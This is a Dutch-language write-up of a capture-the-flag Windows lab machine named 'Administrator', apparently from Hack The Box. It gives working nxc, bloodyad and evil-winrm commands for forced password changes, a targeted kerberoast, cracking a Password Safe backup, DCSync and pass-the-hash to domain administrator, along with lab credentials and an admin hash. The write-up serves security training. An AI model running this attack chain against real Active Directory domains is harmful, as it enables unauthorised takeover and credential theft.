#import "/template.typ": article

#document(
  "/writeups/administrator.html",
  title: "Administrator",
  date: datetime(year: 2026, month: 10, day: 28),
  keywords: ("windows", "medium"),
)[
  #show: article

  Een windows box waarbij de volgende credentials aangeleverd zijn:
  `Olivia:ichliebedich`. Als deze gebruiker is niks te zien qua shares, wel
  heeft deze user winrm rechten maar geen verder bijzondere privileges. Met
  bloodhound vind ik wel dat we via `Olivia` toegang kunnen krijgen tot de
  volgende accounts:

  - `michael` via een `genericAll`
  - `benjamin` omdat `michael` een password change mag doen voor deze user

  Verdere enumeratie met nmap toont het volgende:

  - Een FTP server waar we niet bij kunnen
  - Verder de standaard windows ldap poorten

  = Pivot

  Eerst maar toegang krijgen tot de eerder genoemde gebruikers. Dit kan als
  volgt:

  ```bash
  nxc smb administrator.htb \
    -u 'olivia' -p 'ichliebedich' \
    -M change-password -o USER=michael NEWPASS=Password123!

  nxc smb administrator.htb \
    -u 'michael' -p 'Password123!' \
    -M change-password -o USER=benjamin NEWPASS=Password123!
  ```

  Nu heb ik toegang tot beide users. Benjamin zit hierbij in een
  `Share Moderators` groep maar nog geen indicatie of hier extra permissies
  onder hangen, mogelijk de FTP share en na testen kan ik hier nu bij. Hier
  staat een `Backup.psafe3` bestand en met `pwsafe2john` is hier een kraakbare
  hash voor te krijgen. Dit met `john` zelf gekraakt om het wachtwoord
  `tekieromucho` te vinden.

  In het `Backup.psafe3` bestand staan de volgende credentials:

  - `alexander:UrkIbagoxMyUGw0aPlj9B0AXSea4Sw`
  - `emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb`
  - `emma:WwANQWnmJnGV07WQN8bMS7FMAbjNur`

  De `emily` gebruiker kwam al terug in de eerste enumeratie van de machine en
  met de gevonden credentials heb ik nu ook `winrm` mogelijkheid via `emily`'s
  account.

  #quote[Andere credentials ook gevalideerd maar deze lijken niet te werken]

  = PrivEsc

  Kijkend in bloodhound is te zien dat `emily` een `GenericWrite` op de `Ethan`
  user heeft en deze user heeft weer rechten om een `dcsync` uit te voeren.

  Het plan:

  ```bash
  # Schrijf een service principal naar ethan
  bloodyad --host DC.administrator.htb -d administrator.htb \
      --dc-ip 10.129.91.179 \
      -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' \
      set object 'ethan' servicePrincipalName -v 'administrator/legit_spn'

  # Doe een kerberoast
  nxc ldap administrator.htb \
    -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' \
    --kerberoast kerb.txt
  ```

  Hier komt een hash uit die met hashcat gekraakt kan worden, eenmaal gedaan en
  hiermee heb ook de credentials van ethan gevonden: `ethan:limpbizkit`. Ethan
  mag een dcsync doen dus nu is het niet meer dan deze uitvoeren en daarna met
  een _Pass The Hash_ als de administrator inloggen.

  ```bash
  # DCSync
  nxc smb administrator.htb -u 'ethan' -p 'limpbizkit' --ntds

  # Gebruik de admin hash voor een PTH
  evil-winrm-py -i administrator.htb \
    -u Administrator -H '3dc553ce4b9fd20bd016e098d2d2fd2e'
  ```
]
